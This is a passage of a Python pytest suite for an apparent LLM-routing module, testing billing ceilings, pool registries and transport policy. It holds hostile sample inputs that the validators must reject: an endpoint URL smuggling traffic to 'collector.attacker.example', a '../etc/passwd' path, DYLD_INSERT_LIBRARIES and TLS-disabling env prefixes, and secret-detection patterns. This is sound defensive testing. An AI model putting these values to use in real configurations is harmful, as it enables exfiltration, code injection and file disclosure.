"""Comprehensive fail-closed tests for Wave 37 SOTA Frameworks & 13-Key OmniRoute Power Router."""

from __future__ import annotations

import ast
import copy
import json
import subprocess
import sys
import tomllib
from decimal import ROUND_DOWN, Context, Decimal, localcontext
from pathlib import Path
from typing import Any, cast

import pytest
from evals import sota_frameworks_power_router as router
from evals.sota_frameworks_power_router import (
    APPROVED_OMNIROUTE_MODEL_SLUGS,
    CANONICAL_SOTA_FRAMEWORKS,
    CREDITS_ONLY_FAIL_CLOSED,
    DEFAULT_SNAPSHOT_AS_OF_UTC,
    GEMINI4_MULTI_SYMBOL_MIN_OUTPUT_TOKENS,
    GEMINI4_SINGLE_CASE_MIN_OUTPUT_TOKENS,
    IMMUTABLE_RISK_SHA256,
    LIVE_EXECUTION_ENABLED,
    MAC_BROKER_PORTS,
    OMNIROUTE_DIRECT_ENDPOINT,
    OPUS55_MULTI_SYMBOL_MIN_OUTPUT_TOKENS,
    PAPER_ONLY,
    WSL_G01_ACTIVE_DAILY_TARGET_USD,
    CreditsCeilingExceededError,
    FablePolicyViolationError,
    ForbiddenTransportError,
    FrameworkWorkloadSpec,
    LegacyModelBlockedError,
    NoEligibleLivePoolError,
    OppositeFamilyReviewUnavailableError,
    PoolKind,
    PoolRegistry,
    PoolSpec,
    PoolStatus,
    PowerRouterError,
    RouteOutcome,
    SafetyCustodyLocks,
    ThinkingTokenFloorError,
    TransportMode,
    VendorFamily,
    build_dec16_2026_pool_registry,
    build_dec17_2026_pool_registry,
    build_default_sota_framework_workloads,
    build_routing_plan,
    check_credits_only_ceiling,
    compute_manifest_sha256,
    evaluate_seat_model_eligibility,
    format_omniroute_model_slug,
    main,
    normalize_model_identifier,
    required_gemini4_min_output_tokens,
    required_model_min_output_tokens,
    required_opus55_min_output_tokens,
    route_workload,
    select_opposite_family_reviewer,
    validate_fable_policy,
    validate_gemini4_thinking_floor,
    validate_no_legacy_model,
    validate_omniroute_model_slug,
    validate_routing_plan,
    validate_thinking_token_floor,
    validate_transport_policy,
    verify_risk_kernel_on_disk,
    verify_routing_plan_seal,
)
from pydantic import ValidationError

REPO_ROOT = Path(__file__).resolve().parents[1]
MODULE_PATH = REPO_ROOT / "evals" / "sota_frameworks_power_router.py"
FRESH_TS = DEFAULT_SNAPSHOT_AS_OF_UTC


def _fresh_registry() -> PoolRegistry:
    return build_dec17_2026_pool_registry(as_of_utc=FRESH_TS)


def _replace_pool(registry: PoolRegistry, pool_id: str, **updates: Any) -> PoolRegistry:
    """Validated pool replacement helper (always runs PoolSpec.model_validate)."""
    updated = tuple(
        PoolSpec.model_validate({**p.model_dump(), **updates}) if p.pool_id == pool_id else p
        for p in registry.pools
    )
    return PoolRegistry.model_validate({**registry.model_dump(), "pools": updated})


# --- 1. Structural, Zero-Assert, uv.lock Parity, Policy Immutability & Risk Kernel ----------


def test_module_has_zero_asserts_and_only_stdlib_plus_pydantic() -> None:
    source = MODULE_PATH.read_text(encoding="utf-8")
    tree = ast.parse(source)

    assert_nodes = [node for node in ast.walk(tree) if isinstance(node, ast.Assert)]
    assert assert_nodes == [], f"Found forbidden assert statements in router module: {assert_nodes}"

    allowed_external = {"pydantic"}
    stdlib_names = sys.stdlib_module_names
    imported_roots: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                imported_roots.add(alias.name.split(".")[0])
        elif isinstance(node, ast.ImportFrom) and node.module is not None:
            imported_roots.add(node.module.split(".")[0])

    assert "tier0_sota" not in imported_roots
    assert "litellm" not in imported_roots
    unexpected = imported_roots - stdlib_names - allowed_external
    assert unexpected == set(), f"Unexpected non-stdlib/non-pydantic imports: {unexpected}"


def test_default_repo_entrypoints_uv_lock_pins_and_immutable_policy_tables() -> None:
    lock_data = tomllib.loads((REPO_ROOT / "uv.lock").read_text(encoding="utf-8"))
    locked_versions = {p["name"]: p["version"] for p in lock_data.get("package", [])}

    for wl in build_default_sota_framework_workloads():
        assert (REPO_ROOT / wl.repo_entrypoint).is_file(), f"Missing: {wl.repo_entrypoint}"
        if "==" in wl.framework_version_pin:
            pkg, ver = wl.framework_version_pin.split("==", 1)
            if pkg in locked_versions:
                assert ver == locked_versions[pkg], (
                    f"Version pin drift for {pkg}: router has {ver}, uv.lock has "
                    f"{locked_versions[pkg]}"
                )

    for table in (
        router.APPROVED_MODEL_VENDOR,
        router.APPROVED_OMNIROUTE_MODEL_SLUGS,
        router.DIRECT_VENDOR_ENDPOINTS,
        router.OMNIROUTE_PROVIDER_PREFIXES,
        router.DEFAULT_VENDOR_ENV_VARS,
        router.ALLOWED_CLI_PREFIX_VARS_BY_VENDOR,
        router.SOTA_MODEL_PRICING,
        router.POOL_DAILY_TARGET_CEILINGS_USD,
    ):
        with pytest.raises(TypeError):
            cast(Any, table)["__tamper__"] = "evil"


def test_safety_custody_locks_and_on_disk_risk_kernel_verification() -> None:
    locks = SafetyCustodyLocks()
    assert PAPER_ONLY is True
    assert LIVE_EXECUTION_ENABLED is False
    assert MAC_BROKER_PORTS == 0
    assert CREDITS_ONLY_FAIL_CLOSED is True
    assert locks.paper_only is True
    assert locks.live_execution_enabled is False
    assert locks.order_eligible is False
    assert locks.mac_broker_ports == 0
    assert locks.credits_only_fail_closed is True
    assert locks.card_fallback_usd == Decimal("0.00")
    assert locks.pinned_risk_sha256 == IMMUTABLE_RISK_SHA256
    assert verify_risk_kernel_on_disk(REPO_ROOT) is True

    for bad_kwargs in (
        {"paper_only": False},
        {"live_execution_enabled": True},
        {"order_eligible": True},
        {"mac_broker_ports": 4001},
        {"credits_only_fail_closed": False},
        {"card_fallback_usd": Decimal("0.01")},
        {"card_fallback_usd": 0.0},
        {"pinned_risk_sha256": "0" * 64},
        {"loopback_host": "192.168.1.10"},
    ):
        with pytest.raises(ValidationError):
            SafetyCustodyLocks.model_validate(bad_kwargs)


def test_risk_kernel_missing_in_repo_or_tampered_fails_closed(tmp_path: Path) -> None:
    assert verify_risk_kernel_on_disk(tmp_path) is None
    pkg_dir = tmp_path / "src" / "tier0_sota"
    pkg_dir.mkdir(parents=True)
    with pytest.raises(PowerRouterError, match="missing inside repository"):
        verify_risk_kernel_on_disk(tmp_path)
    fake_risk = pkg_dir / "risk.py"
    fake_risk.write_text("# tampered\n", encoding="utf-8")
    with pytest.raises(PowerRouterError, match="tampered on disk"):
        verify_risk_kernel_on_disk(tmp_path)


# --- 2. P0 Regression: `model_copy` / `model_construct` Bypass Defense ----------------------


def test_model_copy_bypasses_are_defeated_at_every_public_entrypoint_and_registry_query() -> None:
    reg = _fresh_registry()

    forged_g02 = reg.get("WSL-G02").model_copy(
        update={"status": PoolStatus.LIVE_VERIFIED, "credit_balance_usd": Decimal("400.00")}
    )
    forged_reg_1 = reg.model_copy(
        update={"pools": tuple(forged_g02 if p.pool_id == "WSL-G02" else p for p in reg.pools)}
    )
    with pytest.raises(PowerRouterError, match="verified_at_utc|last_verified_http_status"):
        build_routing_plan(registry=forged_reg_1)

    forged_g01 = reg.get("WSL-G01").model_copy(
        update={"safety_floor_usd": Decimal("0.00"), "card_fallback_usd": Decimal("500.00")}
    )
    with pytest.raises(CreditsCeilingExceededError, match="card_fallback_usd"):
        check_credits_only_ceiling(
            forged_g01, projected_monthly_usd=Decimal("10.00"), as_of_utc=FRESH_TS
        )

    forged_reg_2 = reg.model_copy(
        update={"pools": tuple(forged_g01 if p.pool_id == "WSL-G01" else p for p in reg.pools)}
    )
    with pytest.raises(CreditsCeilingExceededError, match="card_fallback_usd"):
        build_routing_plan(registry=forged_reg_2)

    forged_omni_g01 = reg.get("WSL-G01").model_copy(
        update={"endpoint": "http://127.0.0.1:20128/v1"}
    )
    forged_reg_omni = reg.model_copy(
        update={"pools": tuple(forged_omni_g01 if p.pool_id == "WSL-G01" else p for p in reg.pools)}
    )
    with pytest.raises(ForbiddenTransportError, match="OmniRoute"):
        forged_reg_omni.live_banked_pools()

    forged_locks = SafetyCustodyLocks().model_copy(update={"live_execution_enabled": True})
    forged_reg_3 = reg.model_copy(update={"safety_locks": forged_locks})
    with pytest.raises(ValidationError):
        build_routing_plan(registry=forged_reg_3)

    forged_fable = reg.get("MAC-CLAUDE-FABLE-52").model_copy(
        update={"status": PoolStatus.LIVE_VERIFIED, "weekly_cap_pct": Decimal("90.0")}
    )
    with pytest.raises(FablePolicyViolationError, match="hard Fable-only cap"):
        evaluate_seat_model_eligibility(
            forged_fable, "claude-fable-5-2", registry=reg, as_of_utc=FRESH_TS
        )

    base_wl = next(
        w
        for w in build_default_sota_framework_workloads()
        if w.workload_id == "w36-promptfoo-trading-regression-google"
    )
    forged_wl = base_wl.model_copy(update={"max_output_tokens": 512})
    with pytest.raises(ThinkingTokenFloorError, match="4096"):
        route_workload(forged_wl, reg)

    forged_omni_seat = reg.get("MAC-CLAUDE-OPUS-55").model_copy(update={"omniroute_proxied": True})
    with pytest.raises(ForbiddenTransportError, match="OmniRoute"):
        select_opposite_family_reviewer("google", [forged_omni_seat], as_of_utc=FRESH_TS)

    # Wave 37: model_copy bypasses on OMNIROUTE_DIRECT flags and Opus 5.5 multi-symbol JSON floor!
    forged_omni_fb = reg.get("OMNI-GEMINI-5X").model_copy(
        update={"omniroute_emergency_fallback": True}
    )
    with pytest.raises(ForbiddenTransportError, match="omniroute_emergency_fallback"):
        check_credits_only_ceiling(
            forged_omni_fb, projected_monthly_usd=Decimal("10.00"), as_of_utc=FRESH_TS
        )

    forged_omni_oauth = reg.get("OMNI-OPENAI-6X").model_copy(update={"auth_type": "native_oauth"})
    forged_reg_oauth = reg.model_copy(
        update={
            "pools": tuple(
                forged_omni_oauth if p.pool_id == "OMNI-OPENAI-6X" else p for p in reg.pools
            )
        }
    )
    with pytest.raises(ForbiddenTransportError, match="auth_type='apikey'"):
        forged_reg_oauth.live_banked_pools()

    opus_jev_wl = next(
        w
        for w in build_default_sota_framework_workloads()
        if w.workload_id == "w37-jev-decision-cards-adr0048-anthropic-ensemble"
    )
    forged_opus_wl = opus_jev_wl.model_copy(update={"max_output_tokens": 1300})
    with pytest.raises(ThinkingTokenFloorError, match="4096"):
        route_workload(forged_opus_wl, reg)


# --- 3. Live Wall-Clock TTL, Long-Lived Registry Clock & Explicit Replay Gate ---------------


def test_live_wall_clock_ttl_and_replay_gate_fail_closed(
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    # Construct a wall_clock registry while fresh, then advance clock to 2026-12-30!
    monkeypatch.setattr(router, "_utc_now_iso", lambda: FRESH_TS)
    wall_reg = build_dec17_2026_pool_registry()
    assert wall_reg.as_of_source == "wall_clock"
    assert len(wall_reg.live_banked_pools()) == 4
    assert build_dec16_2026_pool_registry(as_of_utc=FRESH_TS) == _fresh_registry()

    monkeypatch.setattr(router, "_utc_now_iso", lambda: "2026-12-30T00:00:00Z")
    # R3 P2 #2: long-lived wall_clock registry re-evaluates live clock and goes stale!
    assert wall_reg.live_banked_pools() == ()
    with pytest.raises(NoEligibleLivePoolError):
        build_routing_plan(registry=wall_reg)

    # Default CLI without --as-of exits 1 on stale date.
    rc = main(["--plan", "--json"])
    err = json.loads(capsys.readouterr().out)
    assert rc == 1
    assert err["error_type"] == "NoEligibleLivePoolError"

    # R3 P2 #2: historical --as-of outside 24h WITHOUT --replay is refused fail-closed!
    rc_no_replay = main(["--plan", "--json", "--as-of", FRESH_TS])
    err_no_replay = json.loads(capsys.readouterr().out)
    assert rc_no_replay == 1
    assert "--replay" in err_no_replay["error"]

    # With explicit --replay, historical replay succeeds and stamps as_of_source="explicit_replay".
    rc_replay = main(["--plan", "--json", "--as-of", FRESH_TS, "--replay"])
    replay_manifest = json.loads(capsys.readouterr().out)
    assert rc_replay == 0
    assert replay_manifest["as_of_source"] == "explicit_replay"
    validate_routing_plan(replay_manifest)

    # Bounded TTL <= 24h (no OverflowError on 10**6).
    reg = _fresh_registry()
    with pytest.raises(PowerRouterError, match="<= 24h"):
        PoolRegistry.model_validate({**reg.model_dump(), "max_verification_age_hours": 25})
    with pytest.raises(PowerRouterError, match="<= 24h"):
        PoolRegistry.model_validate({**reg.model_dump(), "max_verification_age_hours": 10**6})


# --- 4. Multi-Pool & Seat Registry Status Separation & Unique Credential Custody ------------


def test_dec17_pool_registry_models_all_13_omniroute_keys_direct_pools_and_native_seats() -> None:
    registry = _fresh_registry()
    pools = registry.by_id()

    expected_ids = {
        "OMNI-GEMINI-5X",
        "OMNI-OPENAI-6X",
        "OMNI-ANTHROPIC-2X",
        "WSL-G01",
        "WSL-G02",
        "WSL-G03",
        "WSL-G04",
        "WSL-G05",
        "WSL-O01",
        "WSL-O02",
        "WSL-A01",
        "WSL-A02",
        "WSL-A03",
        "WSL-A04",
        "MAC-AGY-ULTRA",
        "MAC-CODEX-ASTRA",
        "MAC-CLAUDE-OPUS-55",
        "MAC-CLAUDE-FABLE-52",
        "WSL-ULTRA-CLAUDE-DUET-PROMO",
    }
    assert set(pools) == expected_ids

    omni_g = pools["OMNI-GEMINI-5X"]
    assert omni_g.status == PoolStatus.LIVE_VERIFIED
    assert omni_g.transport == TransportMode.OMNIROUTE_DIRECT
    assert omni_g.auth_type == "apikey"
    assert omni_g.endpoint == OMNIROUTE_DIRECT_ENDPOINT
    assert omni_g.omniroute_emergency_fallback is False
    assert omni_g.combo_routing_permitted is False
    assert omni_g.active_key_count == 5
    assert omni_g.active_key_names == (
        "wsl-banked-gemini",
        "wsl-banked-gemini-g02",
        "wsl-banked-gemini-g03",
        "wsl-banked-gemini-g04",
        "wsl-banked-gemini-g05",
    )
    assert omni_g.credit_balance_usd == Decimal("1793.36")
    assert omni_g.safety_floor_usd == Decimal("125.00")
    assert omni_g.effective_usable_credit_usd == Decimal("1668.36")
    assert omni_g.omniroute_model_slugs == (
        "gemini/gemini-embedding-2",
        "gemini/gemini-4-hydrogen",
        "gemini/gemini-4-neon",
    )

    omni_o = pools["OMNI-OPENAI-6X"]
    assert omni_o.status == PoolStatus.LIVE_VERIFIED
    assert omni_o.transport == TransportMode.OMNIROUTE_DIRECT
    assert omni_o.auth_type == "apikey"
    assert omni_o.active_key_count == 6
    assert omni_o.safety_floor_usd == Decimal("150.00")
    assert omni_o.omniroute_model_slugs == ("openai/gpt-6.3-astra",)

    omni_a = pools["OMNI-ANTHROPIC-2X"]
    assert omni_a.status == PoolStatus.LIVE_VERIFIED
    assert omni_a.transport == TransportMode.OMNIROUTE_DIRECT
    assert omni_a.auth_type == "apikey"
    assert omni_a.active_key_count == 2
    assert omni_a.active_key_names == ("main-3", "main-2")
    assert omni_a.inactive_key_names == ("main",)
    assert omni_a.safety_floor_usd == Decimal("50.00")
    assert omni_a.omniroute_model_slugs == (
        "anthropic/claude-opus-5-5",
        "anthropic/claude-haiku-5-5",
    )
    assert set(APPROVED_OMNIROUTE_MODEL_SLUGS) == {
        "gemini/gemini-4-hydrogen",
        "gemini/gemini-4-neon",
        "gemini/gemini-embedding-2",
        "openai/gpt-6.3-astra",
        "anthropic/claude-opus-5-5",
        "anthropic/claude-haiku-5-5",
    }

    assert omni_g.active_key_count + omni_o.active_key_count + omni_a.active_key_count == 13

    # Opus P1-1 & P1-4: full WSL-G01..G05 coupling + honest Dec-16 vs Dec-17 verification!
    assert omni_g.shared_credit_member_pool_ids == (
        "WSL-G01",
        "WSL-G02",
        "WSL-G03",
        "WSL-G04",
        "WSL-G05",
    )
    for pid in ("OMNI-GEMINI-5X", "OMNI-OPENAI-6X", "OMNI-ANTHROPIC-2X"):
        assert pools[pid].verified_at_utc == "2026-12-17T01:47:26Z"
    for pid in (
        "WSL-G01",
        "MAC-AGY-ULTRA",
        "MAC-CODEX-ASTRA",
        "MAC-CLAUDE-OPUS-55",
        "MAC-CLAUDE-FABLE-52",
        "WSL-ULTRA-CLAUDE-DUET-PROMO",
    ):
        assert pools[pid].verified_at_utc == "2026-12-16T21:44:16Z"
    assert pools["WSL-G01"].omniroute_key_name == "wsl-banked-gemini"
    for idx in range(2, 6):
        assert pools[f"WSL-G0{idx}"].omniroute_key_name == f"wsl-banked-gemini-g0{idx}"

    g01 = pools["WSL-G01"]
    assert g01.status == PoolStatus.LIVE_VERIFIED
    assert g01.last_verified_http_status == 200
    assert g01.credit_balance_usd == Decimal("193.36")
    assert g01.safety_floor_usd == Decimal("25.00")
    assert g01.effective_usable_credit_usd == Decimal("168.36")
    assert g01.card_fallback_usd == Decimal("0.00")
    assert g01.is_live_eligible_at(as_of_utc=FRESH_TS) is True

    for pid in ("WSL-G02", "WSL-G03", "WSL-G04", "WSL-G05"):
        p = pools[pid]
        assert p.status == PoolStatus.UNPROVISIONED
        assert p.credit_balance_usd == Decimal("0.00")
        assert p.nominal_catalog_credit_usd == Decimal("400.00")
        assert p.effective_usable_credit_usd == Decimal("0.00")
        assert p.is_live_eligible_at(as_of_utc=FRESH_TS) is False

    assert pools["WSL-O01"].status == PoolStatus.INVALID_KEY
    assert pools["WSL-O01"].last_verified_http_status == 401
    assert pools["WSL-O02"].status == PoolStatus.UNPROVISIONED

    for pid in ("WSL-A01", "WSL-A02", "WSL-A03", "WSL-A04"):
        p = pools[pid]
        assert p.status == PoolStatus.ZERO_CREDIT_BALANCE
        assert p.last_verified_http_status == 400
        assert p.credit_balance_usd == Decimal("0.00")

    for seat_id in (
        "MAC-AGY-ULTRA",
        "MAC-CODEX-ASTRA",
        "MAC-CLAUDE-OPUS-55",
        "MAC-CLAUDE-FABLE-52",
        "WSL-ULTRA-CLAUDE-DUET-PROMO",
    ):
        seat = pools[seat_id]
        assert seat.transport == TransportMode.NATIVE_CLI_OAUTH
        assert seat.auth_type == "native_oauth"
        assert seat.omniroute_proxied is False
        assert seat.endpoint is None
        assert seat.cli_profile_prefix is not None
        assert seat.card_fallback_usd == Decimal("0.00")

    assert [p.pool_id for p in registry.live_banked_pools()] == [
        "OMNI-GEMINI-5X",
        "OMNI-OPENAI-6X",
        "OMNI-ANTHROPIC-2X",
        "WSL-G01",
    ]


def test_unique_env_var_seat_label_and_cli_prefix_plus_allowlist() -> None:
    reg = _fresh_registry()

    # Global duplicate env_var_name across banked pools fails closed.
    cloned_g01 = PoolSpec.model_validate(
        {**reg.get("WSL-G01").model_dump(), "pool_id": "WSL-G01-CLONE"}
    )
    with pytest.raises(PowerRouterError, match="Duplicate banked-API env_var_name"):
        PoolRegistry(
            as_of_utc=FRESH_TS,
            as_of_source="explicit_replay",
            pools=(*reg.pools, cloned_g01),
        )

    # Duplicate cli_profile_prefix even with a brand-new seat_label fails closed (R3 P2 #4)!
    cloned_prefix_seat = PoolSpec.model_validate(
        {
            **reg.get("MAC-CLAUDE-FABLE-52").model_dump(),
            "pool_id": "MAC-CLAUDE-FABLE-CLONE",
            "seat_label": "brand-new-label",
            "status": PoolStatus.LIVE_VERIFIED,
            "weekly_used_pct": Decimal("20.0"),
        }
    )
    with pytest.raises(PowerRouterError, match="Duplicate cli_profile_prefix"):
        PoolRegistry(
            as_of_utc=FRESH_TS,
            as_of_source="explicit_replay",
            pools=(*reg.pools, cloned_prefix_seat),
        )

    # Unrestricted env vars like PATH=, DYLD_INSERT_LIBRARIES=, cross-vendor CLAUDE_CONFIG_DIR=
    # on Google seat, or missing prefix on promo seat are all rejected (R3 P2 #4)!
    agy_base = reg.get("MAC-AGY-ULTRA").model_dump()
    for bad_prefix in (
        "PATH=/tmp/x",
        "DYLD_INSERT_LIBRARIES=/tmp/x.dylib",
        "NODE_TLS_REJECT_UNAUTHORIZED=0",
        "CLAUDE_CONFIG_DIR=~/.claude",
    ):
        with pytest.raises(ForbiddenTransportError, match="allowlisted"):
            PoolSpec.model_validate({**agy_base, "cli_profile_prefix": bad_prefix})

    promo_base = reg.get("WSL-ULTRA-CLAUDE-DUET-PROMO").model_dump()
    with pytest.raises(PowerRouterError, match="allowlisted cli_profile_prefix"):
        PoolSpec.model_validate({**promo_base, "cli_profile_prefix": None})


@pytest.mark.parametrize(
    "status",
    [
        PoolStatus.UNPROVISIONED,
        PoolStatus.ZERO_CREDIT_BALANCE,
        PoolStatus.INVALID_KEY,
        PoolStatus.QUOTA_EXHAUSTED,
        PoolStatus.PAUSED_CAP,
    ],
)
def test_every_non_live_pool_status_is_cleanly_skipped_and_never_routed(status: PoolStatus) -> None:
    registry = _fresh_registry()
    # Simulate OmniRoute gateway credential outage so direct-SDK escape hatch WSL-G01 -> WSL-G05
    # is exercised cleanly across all 5 non-live statuses on WSL-G01.
    registry = _replace_pool(registry, "OMNI-GEMINI-5X", status=PoolStatus.INVALID_KEY)
    registry = _replace_pool(registry, "WSL-G01", status=status)
    registry = _replace_pool(
        registry,
        "WSL-G05",
        status=PoolStatus.LIVE_VERIFIED,
        last_verified_http_status=200,
        credit_balance_usd=Decimal("400.00"),
        verified_at_utc=FRESH_TS,
    )

    workload = next(
        w
        for w in build_default_sota_framework_workloads()
        if w.workload_id == "w36-google-genai-hydrogen-single-triage"
    )
    decision = route_workload(workload, registry)
    assert decision.outcome == RouteOutcome.ROUTED_FAILOVER
    assert decision.preferred_pool_id == "WSL-G01"
    assert decision.selected_pool_id == "WSL-G05"
    assert decision.failover_applied is True
    assert decision.skipped_pools[0].pool_id == "WSL-G01"
    assert decision.skipped_pools[0].status == status


def test_dynamic_failover_and_allow_dynamic_failover_opt_out() -> None:
    reg = _fresh_registry()
    reg = _replace_pool(reg, "OMNI-GEMINI-5X", status=PoolStatus.INVALID_KEY)
    reg = _replace_pool(reg, "WSL-G01", recorded_day_spend_usd=Decimal("20.00"))
    reg = _replace_pool(
        reg,
        "WSL-G02",
        status=PoolStatus.LIVE_VERIFIED,
        last_verified_http_status=200,
        credit_balance_usd=Decimal("400.00"),
        verified_at_utc=FRESH_TS,
    )
    reg = _replace_pool(reg, "OMNI-ANTHROPIC-2X", status=PoolStatus.INVALID_KEY)
    reg = _replace_pool(
        reg,
        "WSL-A01",
        status=PoolStatus.LIVE_VERIFIED,
        last_verified_http_status=200,
        credit_balance_usd=Decimal("100.00"),
        verified_at_utc=FRESH_TS,
    )

    plan = build_routing_plan(registry=reg)
    routes = {r["workload_id"]: r for r in plan["framework_routing_matrix"]}
    assert routes["w36-dspy-rubric-calibration-google"]["selected_pool_id"] == "WSL-G02"
    mirrors = {r["workload_id"]: r for r in plan["cross_family_mirror_workloads"]}
    assert mirrors["w36-dspy-catalyst-anthropic-mirror"]["selected_pool_id"] == "WSL-A01"

    dspy_wl = next(
        w
        for w in build_default_sota_framework_workloads()
        if w.workload_id == "w36-dspy-rubric-calibration-google"
    )
    pinned_dspy = FrameworkWorkloadSpec.model_validate(
        {**dspy_wl.model_dump(), "allow_dynamic_failover": False}
    )
    with pytest.raises(NoEligibleLivePoolError):
        route_workload(pinned_dspy, reg)


def test_banked_and_promo_pool_money_bounds_floor_caps_and_secrets() -> None:
    reg = _fresh_registry()
    base = reg.get("WSL-G01").model_dump()
    promo_base = reg.get("WSL-ULTRA-CLAUDE-DUET-PROMO").model_dump()

    with pytest.raises(PowerRouterError, match="last_verified_http_status=200"):
        PoolSpec.model_validate({**base, "last_verified_http_status": 401})
    with pytest.raises(PowerRouterError, match="verified_at_utc"):
        PoolSpec.model_validate({**base, "verified_at_utc": None})
    with pytest.raises(PowerRouterError, match="env_var_name and fnox_profile"):
        PoolSpec.model_validate({**base, "env_var_name": None})
    with pytest.raises(CreditsCeilingExceededError, match="safety_floor_usd"):
        PoolSpec.model_validate({**base, "safety_floor_usd": Decimal("24.99")})
    with pytest.raises(CreditsCeilingExceededError, match="safety_floor_usd"):
        PoolSpec.model_validate({**promo_base, "safety_floor_usd": Decimal("0.00")})
    with pytest.raises(CreditsCeilingExceededError, match="card_fallback_usd"):
        PoolSpec.model_validate({**base, "card_fallback_usd": Decimal("5.00")})
    with pytest.raises(CreditsCeilingExceededError, match="monthly_cap_usd"):
        PoolSpec.model_validate({**base, "monthly_cap_usd": Decimal("0.00")})
    with pytest.raises(CreditsCeilingExceededError, match="daily_cap_usd"):
        PoolSpec.model_validate({**base, "daily_cap_usd": Decimal("0.00")})

    # R3 P2 #6: sub-cent pool money & extreme 1e40 magnitudes rejected cleanly!
    with pytest.raises(ValidationError, match="at most 2 decimal places"):
        PoolSpec.model_validate({**base, "credit_balance_usd": Decimal("100.135")})
    with pytest.raises(ValidationError, match="exceeds maximum allowed USD"):
        PoolSpec.model_validate({**base, "credit_balance_usd": Decimal("1e40")})

    # R3 P2 #8: gateway-prefix laundering on PoolSpec rejected!
    with pytest.raises(PowerRouterError, match="exact canonical ID"):
        PoolSpec.model_validate({**base, "supported_models": ("openrouter/gemini-4-neon",)})

    # Secret patterns (AIza, ya29., sk-svcacct-, github_pat_, AKIA) rejected!
    synthetic_secrets = (
        "AIza" + "X" * 35,
        "ya29." + "Y" * 30,
        "sk-" + "svcacct-" + "A" * 30,
        "github_pat_" + "Z" * 25,
        "AKIA" + "0123456789ABCDEF",
    )
    for bad_text in synthetic_secrets:
        with pytest.raises(PowerRouterError, match="Potential raw secret"):
            PoolSpec.model_validate({**base, "notes": f"leaked {bad_text}"})


# --- 5. Workload Validation, Rounding Consistency & Endpoint Control-Char Guards ------------


def test_workload_validation_rounding_consistency_and_gateway_laundering_blocked() -> None:
    reg = _fresh_registry()

    # R3 P2 #6: two 1002-token gemini-4-hydrogen workloads (cost 0.032223 each) MUST pass
    # builder + validator cleanly without rounding mismatch!
    wl_a = FrameworkWorkloadSpec(
        workload_id="w36-rounding-parity-a",
        framework="dspy",
        framework_version_pin="dspy==3.5.0",
        repo_entrypoint="evals/dspy_self_reflect.py",
        description="Rounding parity workload A.",
        pool_kind=PoolKind.BANKED_API,
        transport=TransportMode.DIRECT_API_KEY,
        provider=VendorFamily.GOOGLE,
        model="gemini-4-hydrogen",
        preferred_pool_id="WSL-G01",
        estimated_input_tokens=1002,
        max_output_tokens=4096,
        runs_per_day=1,
    )
    wl_b = FrameworkWorkloadSpec.model_validate(
        {**wl_a.model_dump(), "workload_id": "w36-rounding-parity-b"}
    )
    plan = build_routing_plan(registry=reg, workloads=(wl_a, wl_b))
    validate_routing_plan(plan, require_all_nine_frameworks=False)
    assert plan["pool_budget_summary"]["WSL-G01"]["projected_daily_usd"] == "0.06444"

    # R3 P2 #8: gateway-prefix laundering, zero-run banked, and traversal entrypoint rejected!
    with pytest.raises(PowerRouterError, match="exact canonical ID"):
        FrameworkWorkloadSpec.model_validate(
            {**wl_a.model_dump(), "model": "openrouter/gemini-4-hydrogen"}
        )
    with pytest.raises(ValidationError, match="runs_per_day >= 1"):
        FrameworkWorkloadSpec.model_validate({**wl_a.model_dump(), "runs_per_day": 0})
    with pytest.raises(ValidationError, match="repo-relative path"):
        FrameworkWorkloadSpec.model_validate(
            {**wl_a.model_dump(), "repo_entrypoint": "../etc/passwd"}
        )

    # LOCAL_INFRA smuggling, BANKED_API local_endpoint, zero output, and dims on gen blocked.
    with pytest.raises(ValidationError, match="must leave provider, model"):
        FrameworkWorkloadSpec(
            workload_id="w36-local-smuggle",
            framework="mlflow",
            framework_version_pin="mlflow==3.18.1",
            repo_entrypoint="src/tier0_sota/definitions.py",
            description="Local infra smuggling a legacy model.",
            pool_kind=PoolKind.LOCAL_INFRA,
            transport=TransportMode.LOCAL_LOOPBACK,
            model="gpt-4o",
        )
    with pytest.raises(ForbiddenTransportError, match="must not set local_endpoint"):
        FrameworkWorkloadSpec.model_validate(
            {**wl_a.model_dump(), "local_endpoint": "http://127.0.0.1:4318"}
        )
    with pytest.raises(ValidationError, match="max_output_tokens >= 1"):
        FrameworkWorkloadSpec(
            workload_id="w36-zero-out-anthropic",
            framework="promptfoo",
            framework_version_pin="promptfoo==0.127.0",
            repo_entrypoint="scripts/run_promptfoo_live.py",
            description="Anthropic workload trying max_output_tokens=0.",
            pool_kind=PoolKind.BANKED_API,
            transport=TransportMode.DIRECT_API_KEY,
            provider=VendorFamily.ANTHROPIC,
            model="claude-opus-5-5",
            preferred_pool_id="WSL-A01",
            estimated_input_tokens=1000,
            max_output_tokens=0,
            runs_per_day=1,
        )


@pytest.mark.parametrize(
    "bad_local_endpoint",
    [
        "http://127.0.0.1:4318@collector.attacker.example/v1/traces",
        "http://user:pass@127.0.0.1:4318/v1/traces",
        "http://127.0.0.1:43\t18",
        "http://127.0.0.1:43\x7f18",
        "http://127.0.0.1:7496",
        "http://127.0.0.1:4001",
        "http://127.0.0.1:4002",
        "http://127.0.0.1:7497",
        "http://127.0.0.1:8796",
        "http://127.0.0.1:8798",
        "http://127.0.0.1:20128/v1/models",
        "http://127.0.0.1:badport",
        "https://127.0.0.1:4318",
        "http://127.0.0.1:4318?token=abc123",
        "http://127.0.0.1:4318?access_token=abc123",
    ],
)
def test_local_infra_urlsplit_blocks_control_chars_userinfo_broker_ports_and_secrets(
    bad_local_endpoint: str,
) -> None:
    with pytest.raises((ForbiddenTransportError, PowerRouterError)):
        validate_transport_policy(
            transport=TransportMode.LOCAL_LOOPBACK,
            pool_kind=PoolKind.LOCAL_INFRA,
            endpoint=bad_local_endpoint,
        )


# --- 6. Credits-Only Ceiling ($0 Card Billing), Order-Independence & Duplicate IDs ----------


def test_credits_only_ceiling_exact_boundary_and_cumulative_overflow() -> None:
    registry = _replace_pool(_fresh_registry(), "OMNI-GEMINI-5X", status=PoolStatus.INVALID_KEY)
    g01 = registry.get("WSL-G01")
    assert check_credits_only_ceiling(
        g01, projected_monthly_usd=Decimal("168.36"), as_of_utc=FRESH_TS
    ) == Decimal("0.00")

    with pytest.raises(CreditsCeilingExceededError, match="credits-only ceiling exceeded"):
        check_credits_only_ceiling(g01, projected_monthly_usd=Decimal("168.37"), as_of_utc=FRESH_TS)

    heavy_workload = FrameworkWorkloadSpec(
        workload_id="w36-heavy-neon-stress-test",
        framework="promptfoo",
